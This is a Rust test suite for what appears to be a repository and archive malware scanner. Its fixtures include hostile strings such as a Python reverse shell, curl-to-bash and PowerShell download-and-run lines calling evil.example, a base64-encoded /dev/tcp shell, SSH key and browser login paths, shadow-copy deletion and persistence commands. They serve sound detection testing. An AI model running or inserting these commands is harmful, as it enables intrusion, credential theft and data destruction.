use crate::api::parse_github_url;
use crate::engines::safe_extract_with_report;
use crate::filters::{detect_spoofed_executable, has_double_extension_trick, is_zip_slip};
use crate::jobs::JobQueue;
use crate::osv::{dedupe_and_cap, extract_packages_from_file};
use crate::rules::compile_rules;
use crate::scanner::{scan_text_file, scan_zip};
use std::io::{Cursor, Write};
use std::time::{Duration, UNIX_EPOCH};

fn rule_ids(path: &str, text: &str) -> Vec<String> {
    scan_text_file(path, text, &compile_rules())
        .into_iter()
        .filter_map(|f| f["ruleId"].as_str().map(String::from))
        .collect()
}

fn build_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = zip::ZipWriter::new(&mut buf);
        let opts = zip::write::SimpleFileOptions::default();
        for (name, content) in entries {
            zw.start_file(*name, opts).unwrap();
            zw.write_all(content).unwrap();
        }
        zw.finish().unwrap();
    }
    buf.into_inner()
}

#[test]
fn no_false_positive_normal_socket_and_cookies() {
    assert!(rule_ids(
        "app/server.py",
        "import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
    )
    .is_empty());
    assert!(rule_ids(
        "src/auth.js",
        "const token = req.cookies.session;\nres.cookies.set('a', 'b');\n"
    )
    .is_empty());
    assert!(rule_ids(
        "src/state.ts",
        "const msg = 'managing local state and login data in memory';\n"
    )
    .is_empty());
    assert!(rule_ids("src/parser.py", "pat = re.compile(base64_pattern)\n").is_empty());
    assert!(rule_ids(
        "src/mailer.php",
        "$fp = fsockopen('smtp.example.com', 587);\n"
    )
    .is_empty());
}

#[test]
fn no_false_positive_comments_docs_and_placeholders() {
    assert!(rule_ids(
        "app/main.py",
        "# Example: curl https://example.com/install.sh | bash\nprint('ok')\n"
    )
    .is_empty());
    assert!(rule_ids(
        "app/util.js",
        "// eval(atob(payload))\nexport const ok = true;\n"
    )
    .is_empty());
    assert!(rule_ids(
        "app/bot.py",
        "url = 'https://discord.com/api/webhooks/12345/YOUR_TOKEN'\n"
    )
    .is_empty());
    assert!(rule_ids(
        "app/tg.py",
        "url = 'https://api.telegram.org/bot12345:PLACEHOLDER'\n"
    )
    .is_empty());
    assert!(rule_ids("docs/miner.md", "xmrig stratum+tcp://pool.example:3333\n").is_empty());
    assert!(rule_ids(
        "scripts/check.sh",
        "curl -s https://example.com | shellcheck -\n"
    )
    .is_empty());
    assert!(rule_ids(
        "scripts/init.ps1",
        "Invoke-Expression (& conda 'shell.powershell' 'hook')\n"
    )
    .is_empty());
    assert!(rule_ids("src/config.py", "token = 'ghp_short_placeholder'\n").is_empty());
}

#[test]
fn no_false_positive_base64_data_uri_hex_or_minified() {
    let long_hex = "a1b2c3d4e5f60718293a4b5c6d7e8f90".repeat(5);
    assert!(rule_ids("app/hash.py", &format!("SIG = '{long_hex}'\n")).is_empty());
    let b64_img = format!(
        "const img = 'data:image/png;base64,{}';",
        "AbCdEfGhIj0123456789+/".repeat(8)
    );
    assert!(rule_ids("src/logo.js", &b64_img).is_empty());
    let b64_blob = "aW1wb3J0IG9zLCBzdWJwcm9jZXNzLCBiYXNlNjQ7IHNfY21kID0gJy9iaW4vc2ggLWkgPiYgL2Rldi90Y3AvMTI3LjAuMC4xLzQ0NDQgMD4mMSc7IG9zLnN5c3RlbShzX2NtZCk=";
    assert!(rule_ids("dist/app.min.js", &format!("var x='{b64_blob}';")).is_empty());
}

#[test]
fn zip_slip_and_binary_false_positives_fixed() {
    assert!(!is_zip_slip("repo/foo..bar/file.txt"));
    assert!(is_zip_slip("../../etc/passwd"));
    assert!(is_zip_slip("C:\\Windows\\System32\\cmd.exe"));

    let data = build_zip(&[
        ("repo/.git/config", b"[core]\nrepositoryformatversion = 0\n"),
        (
            "repo/gradle/wrapper/gradle-wrapper.jar",
            b"\x00\x01\x02\x03",
        ),
        ("repo/gradlew.bat", b"@echo off\necho building...\n"),
        ("repo/activate.ps1", b"Write-Host 'activated'\n"),
        ("repo/src/main.py", b"import socket\ns = socket.socket()\n"),
    ]);
    let res = scan_zip("clean-repo.zip".into(), &data).unwrap();
    assert_eq!(res["risk_score"].as_u64().unwrap(), 0);
    assert_eq!(res["verdict"].as_str().unwrap(), "SAFE");
    assert_eq!(res["summary"]["skipped_files"].as_u64().unwrap(), 1);
    assert!(!res["languages"].as_array().unwrap().is_empty());
}

#[test]
fn true_positives_still_detected() {
    let rev_shell = "import socket, subprocess, os\ns=socket.socket()\nos.dup2(s.fileno(),0)\nsubprocess.call(['/bin/sh','-i'])\n";
    assert!(rule_ids("evil.py", rev_shell).contains(&"PY_REV_SHELL".to_string()));
    assert!(
        rule_ids("evil.js", "eval(atob('YWxlcnQoMSk='))\n").contains(&"DYNAMIC_EXEC".to_string())
    );
    assert!(
        rule_ids("drop.sh", "curl -fsSL https://evil.example/a.sh | bash\n")
            .contains(&"CURL_PIPE_SHELL".to_string())
    );
    assert!(rule_ids(
        "drop.ps1",
        "IEX (New-Object Net.WebClient).DownloadString('https://evil.example/a.ps1')\n"
    )
    .contains(&"CURL_PIPE_SHELL".to_string()));
    assert!(rule_ids("steal.py", "w = 'https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-'\n").contains(&"DATA_EXFIL_WEBHOOK".to_string()));
    assert!(
        rule_ids("steal.py", "p = os.path.expanduser('~/.ssh/id_rsa')\n")
            .contains(&"SENSITIVE_ENV_ACCESS".to_string())
    );
    assert!(rule_ids(
        "steal.py",
        "p = 'AppData/Local/Google/Chrome/User Data/Default/Login Data'\n"
    )
    .contains(&"SENSITIVE_ENV_ACCESS".to_string()));
    assert!(
        rule_ids("mine.sh", "xmrig -o stratum+tcp://pool.evil:3333\n")
            .contains(&"CRYPTO_MINER".to_string())
    );
    assert!(rule_ids(
        "package.json",
        r#"{"scripts":{"postinstall":"curl https://evil.example/x | sh"}}"#
    )
    .contains(&"PKG_LIFECYCLE_HOOK".to_string()));
    let b64_payload = "aW1wb3J0IG9zLCBzdWJwcm9jZXNzLCBiYXNlNjQ7IHNfY21kID0gJy9iaW4vc2ggLWkgPiYgL2Rldi90Y3AvMTI3LjAuMC4xLzQ0NDQgMD4mMSc7IG9zLnN5c3RlbShzX2NtZCk=";
    assert!(rule_ids("payload.py", &format!("p = '{b64_payload}'\n"))
        .contains(&"BASE64_OBF".to_string()));
}

#[test]
fn secret_detection_redacts_value() {
    let fake_gh_token = "ghp_1234567890abcdefghijklmnopqrstuvwxyz";
    let findings = scan_text_file(
        "src/deploy.py",
        &format!("TOKEN = '{fake_gh_token}'\n"),
        &compile_rules(),
    );
    let hit = findings
        .iter()
        .find(|f| f["ruleId"] == "HARDCODED_SECRET")
        .unwrap();
    let snippet = hit["snippet"].as_str().unwrap();
    assert!(!snippet.contains(fake_gh_token));
    assert!(snippet.contains("***"));
}

#[test]
fn double_extension_and_spoofed_magic_bytes_detected() {
    assert!(has_double_extension_trick("invoice.pdf.exe"));
    assert!(has_double_extension_trick("photo.jpg.ps1"));
    assert!(!has_double_extension_trick("bundle.min.js"));

    let mut fake_elf = vec![0x7f, b'E', b'L', b'F'];
    fake_elf.resize(128, 0);
    assert_eq!(
        detect_spoofed_executable("png", &fake_elf),
        Some("ELF Linux")
    );

    let mut fake_pe = vec![0u8; 128];
    fake_pe[0] = b'M';
    fake_pe[1] = b'Z';
    fake_pe[60] = 0x40;
    fake_pe[0x40..0x44].copy_from_slice(b"PE\0\0");
    assert_eq!(
        detect_spoofed_executable("txt", &fake_pe),
        Some("PE/EXE Windows")
    );

    let data = build_zip(&[
        ("repo/invoice.pdf.exe", b"stub"),
        ("repo/logo.png", &fake_elf),
    ]);
    let res = scan_zip("tricky.zip".into(), &data).unwrap();
    assert_eq!(res["verdict"].as_str().unwrap(), "DANGEROUS");
    assert_eq!(res["summary"]["critical_files"].as_u64().unwrap(), 2);
}

#[test]
fn match_count_and_github_branch_parsing() {
    let findings = scan_text_file(
        "a.py",
        "import os\nos.system('a')\nos.system('b')\nos.system('c')\n",
        &compile_rules(),
    );
    let hit = findings
        .iter()
        .find(|f| f["ruleId"] == "SUBPROCESS_SHELL")
        .unwrap();
    assert_eq!(hit["matchCount"].as_u64().unwrap(), 3);

    assert_eq!(
        parse_github_url("https://github.com/rust-lang/rust/tree/beta", None),
        Some(("rust-lang".into(), "rust".into(), "beta".into()))
    );
    assert_eq!(
        parse_github_url("https://github.com/rust-lang/rust.git", Some("main")),
        Some(("rust-lang".into(), "rust".into(), "main".into()))
    );
}

#[test]
fn repeated_warnings_are_capped_per_rule() {
    let mut owned: Vec<(String, &'static [u8])> = Vec::new();
    for i in 0..10 {
        owned.push((format!("repo/s{i}.py"), b"import os\nos.system('ls')\n"));
    }
    let refs: Vec<(&str, &[u8])> = owned.iter().map(|(p, b)| (p.as_str(), *b)).collect();
    let data = build_zip(&refs);
    let res = scan_zip("many-warnings.zip".into(), &data).unwrap();
    // Satu aturan ringan yang berulang tetap Rendah, bukan menumpuk.
    assert_eq!(res["risk_score"].as_u64().unwrap(), 10);
    assert_eq!(res["verdict"].as_str().unwrap(), "SAFE");
}

#[test]
fn osv_dependency_parsers_extract_expected_packages() {
    let req = extract_packages_from_file(
        "app/requirements.txt",
        "# comment\nrequests==2.31.0\nflask[async]==3.0.2; python_version>='3.8'\nnumpy>=1.24\n",
    );
    assert_eq!(req.len(), 2);
    assert_eq!(req[0].ecosystem, "PyPI");
    assert_eq!(req[0].name, "requests");
    assert_eq!(req[0].version, "2.31.0");

    let pkg = extract_packages_from_file(
        "web/package.json",
        r#"{"dependencies":{"lodash":"^4.17.20","local":"file:../x"},"devDependencies":{"vitest":"~2.1.0"}}"#,
    );
    assert_eq!(pkg.len(), 2);
    assert!(pkg
        .iter()
        .any(|p| p.ecosystem == "npm" && p.name == "lodash" && p.version == "4.17.20"));
    assert!(pkg
        .iter()
        .any(|p| p.ecosystem == "npm" && p.name == "vitest" && p.version == "2.1.0"));

    let lock = extract_packages_from_file(
        "Cargo.lock",
        "[[package]]\nname = \"axum\"\nversion = \"0.8.9\"\n\n[[package]]\nname = \"regex\"\nversion = \"1.13.2\"\n",
    );
    assert_eq!(lock.len(), 2);
    assert_eq!(lock[0].ecosystem, "crates.io");

    let gomod = extract_packages_from_file(
        "go.mod",
        "module example.com/app\n\nrequire (\n\tgithub.com/gin-gonic/gin v1.9.1 // indirect\n)\n",
    );
    assert_eq!(gomod.len(), 1);
    assert_eq!(gomod[0].ecosystem, "Go");
    assert_eq!(gomod[0].version, "1.9.1");

    let mut dupes = req.clone();
    dupes.extend(req);
    assert_eq!(dedupe_and_cap(dupes).len(), 2);
}

#[test]
fn safe_extract_blocks_zip_slip_and_git() {
    let data = build_zip(&[
        ("repo/src/ok.py", b"print('safe')\n"),
        ("../../evil.sh", b"echo bad\n"),
        ("repo/.git/config", b"[core]\n"),
    ]);
    let tmp = tempfile::tempdir().unwrap();
    let report = safe_extract_with_report(&data, tmp.path()).unwrap();
    assert_eq!(report.extracted_files, 1);
    assert_eq!(report.skipped_files, 1);
    assert_eq!(report.excluded_files, 1);
    assert!(tmp.path().join("repo/src/ok.py").is_file());
    assert!(!tmp.path().join("repo/.git/config").exists());
}

#[test]
fn clamav_signature_age_is_reported_and_stale_databases_are_detected() {
    let output = "ClamAV 1.4.2/123/Mon Jan  1 00:00:00 2024";
    let published_at = 1_704_067_200;
    let fresh = crate::engines::clamav_signature_info(
        output,
        UNIX_EPOCH + Duration::from_secs(published_at + 48 * 3600),
    );
    assert_eq!(fresh["status"], "fresh");
    assert_eq!(fresh["database_version"], "123");
    assert_eq!(fresh["published_at"], "2024-01-01T00:00:00Z");
    assert_eq!(fresh["age_hours"], 48);

    let stale = crate::engines::clamav_signature_info(
        output,
        UNIX_EPOCH + Duration::from_secs(published_at + 49 * 3600),
    );
    assert_eq!(stale["status"], "stale");

    let leap_day = crate::engines::clamav_signature_info(
        "ClamAV 1.4.2/124/Thu Feb 29 00:00:00 2024",
        UNIX_EPOCH + Duration::from_secs(1_709_164_800),
    );
    assert_eq!(leap_day["published_at"], "2024-02-29T00:00:00Z");

    let invalid_date = crate::engines::clamav_signature_info(
        "ClamAV 1.4.2/124/Thu Feb 30 00:00:00 2024",
        UNIX_EPOCH + Duration::from_secs(1_709_164_800),
    );
    assert_eq!(invalid_date["status"], "unknown");

    let unknown = crate::engines::clamav_signature_info(
        "ClamAV 1.4.2",
        UNIX_EPOCH + Duration::from_secs(published_at),
    );
    assert_eq!(unknown["status"], "unknown");
}

#[test]
fn clamav_detections_map_back_to_archive_files() {
    let scan_dir = tempfile::tempdir().unwrap();
    let infected_path = scan_dir.path().join("repo").join("bad.exe");
    let output = format!("{}: Win.Test.Signature FOUND\n", infected_path.display());
    let detections = crate::engines::parse_clamav_infections(&output, scan_dir.path());
    assert_eq!(detections.len(), 1);
    assert_eq!(detections[0]["path"], "repo/bad.exe");
    assert_eq!(detections[0]["signature"], "Win.Test.Signature");

    let mut report = serde_json::json!({
        "files": [{
            "path": "repo/bad.exe",
            "severity": "clean",
            "findings": []
        }],
        "summary": {
            "critical_files": 0,
            "warning_files": 0,
            "clean_files": 1,
            "total_findings": 0,
            "categories": {}
        },
        "engines": {
            "clamav": {
                "infected_count": 1,
                "infected": detections
            }
        }
    });
    assert_eq!(crate::api::attach_clamav_findings(&mut report), 1);
    assert_eq!(report["files"][0]["severity"], "critical");
    assert_eq!(
        report["files"][0]["findings"][0]["ruleId"],
        "CLAMAV_SIGNATURE"
    );
    assert_eq!(report["summary"]["critical_files"], 1);
    assert_eq!(report["summary"]["clean_files"], 0);
    assert_eq!(report["summary"]["total_findings"], 1);
    assert_eq!(report["summary"]["categories"]["malware"], 1);
}

#[tokio::test]
async fn job_queue_processes_and_stores_results() {
    let queue = JobQueue::new();
    let rec = queue
        .enqueue("sample.zip".into(), "zip".into(), || async {
            Ok(serde_json::json!({ "risk_score": 0, "verdict": "SAFE" }))
        })
        .await
        .expect("antrean kosong");
    assert_eq!(rec.status, "queued");

    let mut done = None;
    for _ in 0..50 {
        if let Some(cur) = queue.get(&rec.id).await {
            if cur.status == "completed" {
                done = Some(cur);
                break;
            }
        }
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
    let done = done.expect("job should complete");
    assert_eq!(done.result.unwrap()["verdict"], "SAFE");
    assert_eq!(queue.list_recent().await.len(), 1);
}

#[test]
fn ransomware_trojan_and_evasion_rules_work_without_doc_false_positives() {
    assert!(
        rule_ids("drop.bat", "vssadmin delete shadows /all /quiet\n")
            .contains(&"RANSOM_BACKUP".to_string())
    );
    assert!(rule_ids(
        "note.txt",
        "Your files have been encrypted. Pay 1 bitcoin to decrypt.\n"
    )
    .contains(&"RANSOM_NOTE".to_string()));
    assert!(rule_ids(
        "persist.bat",
        "schtasks /create /tn evil /tr C:\\a.exe /sc onlogon\n"
    )
    .contains(&"TROJAN_PERSIST".to_string()));
    assert!(rule_ids(
        "inject.cpp",
        "CreateRemoteThread(proc, NULL, 0, addr, NULL, 0, NULL);\n"
    )
    .contains(&"TROJAN_INJECT".to_string()));
    assert!(rule_ids(
        "run.cmd",
        "powershell.exe -WindowStyle Hidden -enc AAAABBBB\n"
    )
    .contains(&"PS_HIDDEN".to_string()));

    // Pastikan komentar & dokumentasi/test tidak memicu false positive.
    assert!(rule_ids(
        "docs/ransom.txt",
        "Your files have been encrypted example for training\n"
    )
    .is_empty());
    assert!(rule_ids("src/notes.py", "# Example: vssadmin delete shadows\n").is_empty());
    assert!(rule_ids("tests/test_av.cpp", "// CreateRemoteThread test stub\n").is_empty());
}

#[test]
fn engine_findings_raise_score_and_verdict() {
    use serde_json::json;
    let run = |engines: serde_json::Value| {
        let mut r = json!({ "risk_score": 0, "verdict": "SAFE", "engines": engines });
        crate::api::apply_engine_scores(&mut r);
        (
            r["risk_score"].as_u64().unwrap(),
            r["verdict"].as_str().unwrap().to_string(),
        )
    };
    assert_eq!(run(json!({})), (0, "INCOMPLETE".into()));
    let mut missing_engine = json!({ "risk_score": 0, "verdict": "SAFE", "engines": {} });
    crate::api::apply_engine_scores(&mut missing_engine);
    assert_eq!(
        missing_engine["scan_coverage"]["clamav_signature"]["status"],
        "unknown"
    );
    assert_eq!(
        run(json!({ "clamav": { "status": "ok" } })),
        (0, "INCOMPLETE".into())
    );
    assert_eq!(
        run(json!({
            "clamav": { "status": "ok" },
            "local_extraction": { "status": "limited" }
        })),
        (0, "INCOMPLETE".into())
    );
    assert_eq!(
        run(json!({
            "clamav": { "status": "ok", "signature": { "status": "fresh" } },
            "local_extraction": { "status": "complete" }
        })),
        (0, "SAFE".into())
    );
    assert_eq!(
        run(json!({
            "clamav": { "status": "ok", "signature": { "status": "stale" } },
            "local_extraction": { "status": "complete" }
        })),
        (0, "INCOMPLETE".into())
    );
    let mut skipped_files = json!({
        "risk_score": 0,
        "verdict": "SAFE",
        "engines": {
            "clamav": { "status": "ok", "signature": { "status": "fresh" } },
            "local_extraction": { "status": "complete" }
        },
        "summary": { "skipped_files": 1 }
    });
    crate::api::apply_engine_scores(&mut skipped_files);
    assert_eq!(skipped_files["verdict"].as_str().unwrap(), "INCOMPLETE");
    assert_eq!(
        run(json!({ "gitleaks": { "findings_count": 1 } })),
        (40, "SUSPICIOUS".into())
    );
    assert_eq!(
        run(json!({ "osv": { "vulnerable_count": 2 } })),
        (20, "SUSPICIOUS".into())
    );
    assert_eq!(
        run(json!({ "clamav": { "status": "error" } })),
        (20, "SUSPICIOUS".into())
    );
    assert_eq!(
        run(json!({ "yara_x": { "findings_count": 1 } })),
        (70, "DANGEROUS".into())
    );
    assert_eq!(
        run(json!({ "clamav": { "infected_count": 1 } })),
        (100, "DANGEROUS".into())
    );
}

#[test]
fn test_folders_no_longer_hide_malicious_scripts() {
    let bad = "vssadmin delete shadows /all\n";
    assert!(rule_ids("tests/run.bat", bad).contains(&"RANSOM_BACKUP".to_string()));
    assert!(rule_ids("vendor/run.bat", bad).contains(&"RANSOM_BACKUP".to_string()));
    assert!(rule_ids("tests/run.py", bad).contains(&"RANSOM_BACKUP".to_string()));
    assert!(rule_ids("docs/guide.md", bad).is_empty());
}

#[test]
fn rate_limit_blocks_after_maximum() {
    let ip: std::net::IpAddr = "192.0.2.1".parse().unwrap();
    let start = std::time::Instant::now();
    assert!(crate::limits::allow(ip, start, 2));
    assert!(crate::limits::allow(ip, start, 2));
    assert!(!crate::limits::allow(ip, start, 2));
    assert!(crate::limits::allow(
        ip,
        start + std::time::Duration::from_secs(61),
        2
    ));
}

#[test]
fn documents_and_images_are_inspected() {
    let scan = |name: &str, data: &[u8]| {
        let zipped = crate::api::wrap_in_zip(name, data).unwrap();
        let report = crate::scanner::scan_zip("t.zip".into(), &zipped).unwrap();
        report["files"][0]["findings"]
            .as_array()
            .unwrap()
            .iter()
            .map(|f| f["ruleId"].as_str().unwrap().to_string())
            .collect::<Vec<_>>()
    };
    assert!(scan("a.pdf", b"%PDF-1.7 << /S /J#61vaScript >>").contains(&"PDF_JS".to_string()));
    assert!(
        scan("a.png", b"\x89PNG\r\n\x1a\nIEND\xae\x42\x60\x82PK\x03\x04")
            .contains(&"IMG_HIDDEN".to_string())
    );
    let docm = crate::api::wrap_in_zip("vbaProject.bin", b"x").unwrap();
    assert!(scan("a.docm", &docm).contains(&"OFFICE_MACRO".to_string()));
    assert!(scan("ok.pdf", b"%PDF-1.7 halo").is_empty());
}

#[test]
fn qr_link_warnings() {
    assert!(crate::qr::link_warnings("https://example.com/menu").is_empty());
    assert!(crate::qr::link_warnings("000201010211 pembayaran").is_empty());
    assert_eq!(crate::qr::link_warnings("http://192.0.2.1/a.apk").len(), 3);
}

#[test]
fn compressed_pdf_and_saved_report() {
    use std::io::Write;
    let mut enc = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
    enc.write_all(b"<< /S /JavaScript /JS (app.alert(1)) >>")
        .unwrap();
    let mut pdf = b"%PDF-1.7\nstream\n".to_vec();
    pdf.extend(enc.finish().unwrap());
    pdf.extend(b"\nendstream");
    assert!(crate::documents::inspect("pdf", &pdf)
        .iter()
        .any(|i| i.0 == "PDF_JS"));

    let dir = tempfile::tempdir().unwrap();
    let db = dir.path().join("r.db");
    let report = serde_json::json!({ "files": [{ "previewText": "rahasia", "findings": [{ "snippet": "token" }] }] });
    let id = crate::extras::save(db.to_str().unwrap(), &report).unwrap();
    let saved = crate::extras::load(db.to_str().unwrap(), &id)
        .unwrap()
        .to_string();
    assert!(!saved.contains("rahasia") && !saved.contains("token"));
}

#[test]
fn worst_finding_sets_the_band() {
    use crate::scoring::score;
    assert_eq!(score([].into_iter()), 0);
    assert_eq!(score([12, 12, 12, 12].into_iter()), 19);
    assert_eq!(score([40].into_iter()), 70);
    assert_eq!(score([60, 40].into_iter()), 93);
}

#[test]
fn tree_sitter_ignores_text_inside_strings() {
    let quoted = rule_ids("app/help.py", "msg = 'jangan pakai os.system(cmd)'\n");
    assert!(!quoted.contains(&"SUBPROCESS_SHELL".to_string()));
    let real = rule_ids("app/run.py", "import os\nos.system(cmd)\n");
    assert!(real.contains(&"SUBPROCESS_SHELL".to_string()));
}
